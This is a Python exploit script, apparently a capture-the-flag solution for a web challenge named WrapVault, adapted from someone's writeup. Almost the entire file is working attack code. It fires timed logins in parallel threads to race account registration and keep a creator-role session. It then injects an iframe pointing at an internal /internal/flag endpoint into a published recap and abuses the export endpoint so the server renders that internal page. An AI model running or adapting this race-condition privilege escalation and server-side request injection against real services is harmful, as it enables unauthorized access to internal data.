#!/usr/bin/env python3
"""WrapVault local exploit: race login for a creator session, then export.

Straight from miauzxw's writeup:
  1) fire logins every 100ms while register is still in flight
  2) a session made ~0.1-0.2s after register completes keeps the creator role
  3) publish a recap with an iframe to http://localhost:3000/internal/flag
  4) call /api/v1/recaps/export with the raced cookie -> flag in the PDF/render

Usage: python3 race_and_export.py http://127.0.0.1:6015
"""
import sys, threading, time, json, urllib.request, urllib.parse, urllib.error, http.cookiejar

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:6015"
name = sys.argv[2] if len(sys.argv) > 2 else "race" + str(int(time.time()))
email = f"cha.{name}@proton.me"
pw = "Wr4pv4ult!2026"

out = []
t0 = None

def login(delay):
    time.sleep(delay)
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    op.open(urllib.request.Request(BASE + "/api/auth/login",
            data=json.dumps({"email": email, "password": pw}).encode(),
            headers={"Content-Type": "application/json"}), timeout=8).read()
    t = round(time.time() - t0, 3)
    try:
        r = op.open(urllib.request.Request(BASE + "/api/v1/recaps/snapshot",
                data=json.dumps({"recapId": 1}).encode(),
                headers={"Content-Type": "application/json"}), timeout=8).read()
        body = r.decode()
    except urllib.error.HTTPError as e:
        body = f"HTTP {e.code}"
    cookie = next((c.value for c in cj if c.name == "wv_session"), "")
    out.append((t, body, cookie))

threads = [threading.Thread(target=login, args=(d,)) for d in [i/10 for i in range(1, 9)]]
t0 = time.time()
[t.start() for t in threads]
reg = urllib.request.urlopen(urllib.request.Request(BASE + "/api/auth/register",
        data=json.dumps({"email": email, "username": "cha_" + name, "password": pw}).encode(),
        headers={"Content-Type": "application/json"}), timeout=8).read()
print("register:", reg.decode())
[t.join() for t in threads]

winner = None
for t, r, c in sorted(out):
    print(f"  t={t}  {r}  cookie={c[:12]}...")
    if "queued" in r and not winner:
        winner = c
if not winner:
    print("no creator session won — retry with a fresh name"); sys.exit(1)

payload = ('# Loops 6\n\n<p>P=/internal/flag</p>'
           '<iframe src="http://localhost:3000/internal/flag" width="700" height="60"></iframe>')
cj = http.cookiejar.CookieJar(); cj.set_cookie(http.cookiejar.Cookie(0, 'wv_session', winner, None, False,
    '127.0.0.1', False, False, '/', True, False, None, True, None, None, {}))
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
r = op.open(urllib.request.Request(BASE + "/recaps",
        data=urllib.parse.urlencode({"title": "Late night loops", "description": payload}).encode()), timeout=8)
loc = r.geturl()          # urllib follows the 302 to /recaps/<id>
rid = loc.rstrip("/").rsplit("/", 1)[-1]
print("recap id:", rid)
res = op.open(urllib.request.Request(BASE + "/api/v1/recaps/export",
        data=json.dumps({"recapId": int(rid)}).encode(),
        headers={"Content-Type": "application/json"}), timeout=8).read().decode()
print("export contains flag:", "flag{" in res)
print(res[:600])
